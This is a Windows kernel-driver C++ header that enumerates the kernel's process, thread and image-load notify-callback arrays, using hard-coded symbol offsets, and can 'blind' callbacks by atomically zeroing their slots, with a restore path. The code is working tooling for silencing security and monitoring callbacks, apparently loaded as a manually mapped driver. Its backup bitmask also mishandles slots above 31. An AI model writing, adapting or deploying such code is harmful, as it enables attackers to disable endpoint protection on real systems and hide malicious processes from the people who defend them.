#pragma once
#ifndef VENICE_CALLBACKS_HPP
#define VENICE_CALLBACKS_HPP

#include <ntifs.h>
#include <stddef.h>
#include "helper.hpp"

//
// ============================================================
// P3-1 Kernel notify-routine callback enumeration / blinding
//
// 0x911 CALLBACK_QUERY : enumerate the PspCreateProcessNotifyRoutine /
//                        PspCreateThreadNotifyRoutine /
//                        PspLoadImageNotifyRoutine slots.
// 0x912 CALLBACK_BLIND : zero one slot (original saved) or restore it.
//
// Array RVAs are public symbols of ntkrnlmp.pdb 10.0.26100.10248:
//   PspCreateProcessNotifyRoutine 0xF06280
//   PspCreateThreadNotifyRoutine  0xF06480
//   PspLoadImageNotifyRoutine     0xF06680
// The next symbol is +0x200, so each array has 64 entries. The ntoskrnl
// base is resolved at runtime (ZwClose -> MZ scan) and the array address
// is validated to lie inside that image before any read/write. Reads use
// MmCopyMemory; the slot write is an atomic 8-byte InterlockedExchange64
// on the kernel .data address. A failed validation returns an error and
// never writes (the mapped driver has no exception directory, so a bad
// dereference would bugcheck).
// ============================================================
//

#define IOCTL_HELPER_CALLBACK_QUERY \
    CTL_CODE(FILE_DEVICE_UNKNOWN, 0x911, METHOD_BUFFERED, FILE_READ_ACCESS | FILE_WRITE_ACCESS)
#define IOCTL_HELPER_CALLBACK_BLIND \
    CTL_CODE(FILE_DEVICE_UNKNOWN, 0x912, METHOD_BUFFERED, FILE_READ_ACCESS | FILE_WRITE_ACCESS)

#define CB_KIND_PROCESS 0UL
#define CB_KIND_THREAD  1UL
#define CB_KIND_IMAGE   2UL
#define CB_KIND_COUNT   3UL
#define CB_SLOTS        64UL

#define CB_RVA_PROCESS 0xF06280ULL
#define CB_RVA_THREAD  0xF06480ULL
#define CB_RVA_IMAGE   0xF06680ULL

#pragma pack(push, 8)
typedef struct _CALLBACK_ENTRY_INFO
{
    ULONG Slot;
    ULONG Flags;          // bit0: block plausible, bit1: function plausible, bits8-10: raw slot low bits
    ULONGLONG Block;      // EX_CALLBACK_ROUTINE_BLOCK pointer (slot value with low 3 bits cleared)
    ULONGLONG Function;   // candidate function pointer inside the block
    ULONGLONG Context;    // candidate context pointer inside the block
    ULONGLONG Raw[4];     // first 0x20 bytes of the block (layout diagnostics)
} CALLBACK_ENTRY_INFO;

typedef struct _CALLBACK_QUERY_REQUEST
{
    ULONG Kind;            // in: 0 process, 1 thread, 2 image
    ULONG MaxEntries;      // in: 1..64
    ULONG EntryCount;      // out
    NTSTATUS ResultStatus; // out
    ULONG Reserved;
    ULONG Reserved2;
    ULONGLONG ArrayAddress; // out
    ULONGLONG NtBase;       // out
    CALLBACK_ENTRY_INFO Entries[CB_SLOTS];
} CALLBACK_QUERY_REQUEST;

typedef struct _CALLBACK_BLIND_REQUEST
{
    ULONG Kind;              // in: 0 process, 1 thread, 2 image
    ULONG Slot;              // in: 0..63
    ULONG Action;            // in: 0 = blind (save + zero), 1 = restore
    ULONG Reserved;
    ULONGLONG ExpectedBlock; // in: 0 = any, else the current slot value must match
    ULONGLONG OldValue;      // out: slot value before the operation
    ULONGLONG NewValue;      // out: slot value after the operation
    NTSTATUS ResultStatus;   // out
    ULONG Reserved2;
} CALLBACK_BLIND_REQUEST;
#pragma pack(pop)

static_assert(sizeof(CALLBACK_ENTRY_INFO) == 64, "callback entry ABI");
static_assert(sizeof(CALLBACK_QUERY_REQUEST) == 4136, "callback query ABI");
static_assert(offsetof(CALLBACK_QUERY_REQUEST, ResultStatus) == 12, "callback query status offset");
static_assert(sizeof(CALLBACK_BLIND_REQUEST) == 48, "callback blind ABI");
static_assert(offsetof(CALLBACK_BLIND_REQUEST, ResultStatus) == 40, "callback blind status offset");

namespace helper
{
    namespace callbacks
    {
        struct BACKUP
        {
            ULONGLONG Original[CB_KIND_COUNT][CB_SLOTS];
            ULONG Saved[CB_KIND_COUNT]; // bitmask of blinded slots per kind
        };

        inline BACKUP& Backup()
        {
            static BACKUP b = {};
            return b;
        }

        inline ULONGLONG KindRva(ULONG kind)
        {
            return kind == CB_KIND_PROCESS ? CB_RVA_PROCESS :
                   kind == CB_KIND_THREAD ? CB_RVA_THREAD :
                   kind == CB_KIND_IMAGE ? CB_RVA_IMAGE : 0;
        }

        inline bool IsKernelPointer(ULONGLONG v)
        {
            return v >= 0xFFFF800000000000ULL;
        }

        inline bool ResolveArray(ULONG kind, ULONGLONG* array, ULONGLONG* nt_base)
        {
            SIZE_T nt_size = 0;
            PVOID base = helper::process::terminate_thread_internal::ResolveNtImageBase(&nt_size);
            if (!base) return false;
            const ULONGLONG rva = KindRva(kind);
            if (!rva) return false;
            if (nt_size <= rva + CB_SLOTS * 8) return false;
            *nt_base = reinterpret_cast<ULONGLONG>(base);
            *array = *nt_base + rva;
            return true;
        }

        inline bool ReadSlot(ULONGLONG array, ULONG slot, ULONGLONG* value)
        {
            MM_COPY_ADDRESS source = {};
            source.VirtualAddress = reinterpret_cast<PVOID>(array + static_cast<ULONGLONG>(slot) * 8);
            SIZE_T copied = 0;
            NTSTATUS st = MmCopyMemory(value, source, sizeof(*value), MM_COPY_MEMORY_VIRTUAL, &copied);
            return NT_SUCCESS(st) && copied == sizeof(*value);
        }

        inline NTSTATUS HandleQuery(CALLBACK_QUERY_REQUEST* request)
        {
            if (!request) return STATUS_INVALID_PARAMETER;
            request->EntryCount = 0;
            request->ArrayAddress = 0;
            request->NtBase = 0;
            if (KeGetCurrentIrql() != PASSIVE_LEVEL) return STATUS_INVALID_DEVICE_STATE;
            if (request->Kind >= CB_KIND_COUNT || request->MaxEntries == 0 || request->MaxEntries > CB_SLOTS)
                return STATUS_INVALID_PARAMETER;

            ULONGLONG array = 0;
            ULONGLONG nt_base = 0;
            if (!ResolveArray(request->Kind, &array, &nt_base)) return STATUS_NOT_SUPPORTED;
            request->ArrayAddress = array;
            request->NtBase = nt_base;

            ULONG count = 0;
            for (ULONG i = 0; i < CB_SLOTS && count < request->MaxEntries; ++i)
            {
                ULONGLONG block = 0;
                if (!ReadSlot(array, i, &block) || block == 0) continue;
                CALLBACK_ENTRY_INFO info = {};
                info.Slot = i;
                // The low 3 bits of a Psp*NotifyRoutine slot are flags (Ex
                // callbacks etc.); the real block pointer has them cleared.
                const ULONGLONG block_pointer = block & ~7ULL;
                info.Block = block_pointer;
                info.Flags = static_cast<ULONG>(block & 7ULL) << 8;
                if (IsKernelPointer(block_pointer))
                {
                    info.Flags |= 1;
                    // EX_CALLBACK_ROUTINE_BLOCK: RundownRef(0x00), List(0x08),
                    // Function(0x18), Context(0x20).
                    UCHAR raw[0x28] = {};
                    MM_COPY_ADDRESS src = {};
                    src.VirtualAddress = reinterpret_cast<PVOID>(block_pointer);
                    SIZE_T copied = 0;
                    if (NT_SUCCESS(MmCopyMemory(raw, src, sizeof(raw), MM_COPY_MEMORY_VIRTUAL, &copied)) &&
                        copied == sizeof(raw))
                    {
                        for (int q = 0; q < 4; ++q)
                            info.Raw[q] = *reinterpret_cast<const ULONGLONG*>(raw + q * 8);
                        // Observed Windows 11 26100 layout of the block: the
                        // callback function pointer is at +0x00 (raw[0] is a
                        // kernel text pointer for every slot), +0x08 is a small
                        // integer, +0x18 carries a pool-tag-like value. The
                        // old ReactOS-style +0x18 Function offset was wrong.
                        const ULONGLONG fn = *reinterpret_cast<const ULONGLONG*>(raw + 0x00);
                        const ULONGLONG ctx = *reinterpret_cast<const ULONGLONG*>(raw + 0x08);
                        if (IsKernelPointer(fn)) { info.Function = fn; info.Flags |= 2; }
                        info.Context = ctx;
                    }
                }
                request->Entries[count++] = info;
            }
            request->EntryCount = count;
            return STATUS_SUCCESS;
        }

        inline NTSTATUS HandleBlind(CALLBACK_BLIND_REQUEST* request)
        {
            if (!request) return STATUS_INVALID_PARAMETER;
            request->OldValue = 0;
            request->NewValue = 0;
            if (KeGetCurrentIrql() != PASSIVE_LEVEL) return STATUS_INVALID_DEVICE_STATE;
            if (request->Kind >= CB_KIND_COUNT || request->Slot >= CB_SLOTS || request->Action > 1)
                return STATUS_INVALID_PARAMETER;

            ULONGLONG array = 0;
            ULONGLONG nt_base = 0;
            if (!ResolveArray(request->Kind, &array, &nt_base)) return STATUS_NOT_SUPPORTED;

            volatile LONG64* slot_address =
                reinterpret_cast<volatile LONG64*>(array + static_cast<ULONGLONG>(request->Slot) * 8);
            ULONGLONG current = 0;
            if (!ReadSlot(array, request->Slot, &current)) return STATUS_UNSUCCESSFUL;
            request->OldValue = current;

            auto& backup = Backup();
            const ULONG bit = 1UL << request->Slot;

            if (request->Action == 0)
            {
                if (current == 0) return STATUS_NOT_FOUND;
                if (!IsKernelPointer(current)) return STATUS_INVALID_PARAMETER;
                if (request->ExpectedBlock != 0 &&
                    (request->ExpectedBlock & ~7ULL) != (current & ~7ULL))
                    return STATUS_INVALID_PARAMETER;
                if (backup.Saved[request->Kind] & bit) return STATUS_ALREADY_REGISTERED;
                backup.Original[request->Kind][request->Slot] = current;
                backup.Saved[request->Kind] |= bit;
                InterlockedExchange64(slot_address, 0);
                request->NewValue = 0;
                return STATUS_SUCCESS;
            }

            // Action 1: restore the saved pointer.
            if (!(backup.Saved[request->Kind] & bit)) return STATUS_NOT_FOUND;
            if (current != 0) return STATUS_INVALID_DEVICE_STATE;
            const ULONGLONG original = backup.Original[request->Kind][request->Slot];
            InterlockedExchange64(slot_address, static_cast<LONG64>(original));
            backup.Saved[request->Kind] &= ~bit;
            request->NewValue = original;
            return STATUS_SUCCESS;
        }
    }
}

#endif
